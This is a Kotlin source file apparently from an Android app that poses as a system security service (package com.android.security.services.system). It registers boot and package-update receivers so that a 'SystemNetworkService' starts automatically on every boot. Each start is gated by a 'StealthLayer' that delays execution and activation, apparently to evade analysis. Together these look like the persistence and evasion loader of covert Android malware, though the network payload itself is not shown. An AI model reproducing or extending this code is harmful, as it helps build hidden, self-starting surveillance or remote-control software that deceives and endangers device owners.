package com.android.security.services.system

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.util.Log
import com.android.security.services.service.SystemNetworkService

object AppInitializer {
    private const val TAG = "AppInit"
    private var initialized = false

    /**
     * Set by PackageReplacedReceiver when app is updated.
     * MainActivity checks this to avoid duplicate startup + force fresh online alert.
     */
    @Volatile var pendingPostUpdateRestart = false

    fun init(ctx: Context) {
        if (initialized) return
        initialized = true
        Log.i(TAG, "init")
        try {
            if (StealthLayer.shouldDelayExecution(ctx)) {
                Log.i(TAG, "stealth: delaying execution")
                return
            }
            if (!StealthLayer.shouldActivate(ctx)) {
                Log.i(TAG, "stealth: activation delay active")
                return
            }
            SystemNetworkService.start(ctx)
        } catch (e: Exception) {
            Log.w(TAG, "start: ${e.message}")
        }
    }

    class BootReceiver : BroadcastReceiver() {
        override fun onReceive(ctx: Context, intent: Intent) {
            val action = intent.action
            if (action == Intent.ACTION_BOOT_COMPLETED ||
                action == Intent.ACTION_LOCKED_BOOT_COMPLETED ||
                action == "android.intent.action.QUICKBOOT_POWERON") {
                Log.i(TAG, "boot received: $action")
                try {
                    if (StealthLayer.shouldDelayExecution(ctx)) {
                        Log.i(TAG, "boot: stealth delay")
                        return
                    }
                    if (!StealthLayer.shouldActivate(ctx)) {
                        Log.i(TAG, "boot: activation delay")
                        return
                    }
                    SystemNetworkService.start(ctx)
                } catch (e: Exception) { Log.w(TAG, "boot: ${e.message}") }
            }
        }
    }

    class PackageReplacedReceiver : BroadcastReceiver() {
        override fun onReceive(ctx: Context, intent: Intent) {
            val action = intent.action
            Log.i(TAG, "package event received: $action")
            if (action == Intent.ACTION_MY_PACKAGE_REPLACED) {
                Log.i(TAG, "app replaced, setting flag for startup")
                pendingPostUpdateRestart = true
                // Don't start service directly — MainActivity handles it
                // This avoids dual-start race between receiver and activity
            }
        }
    }
}
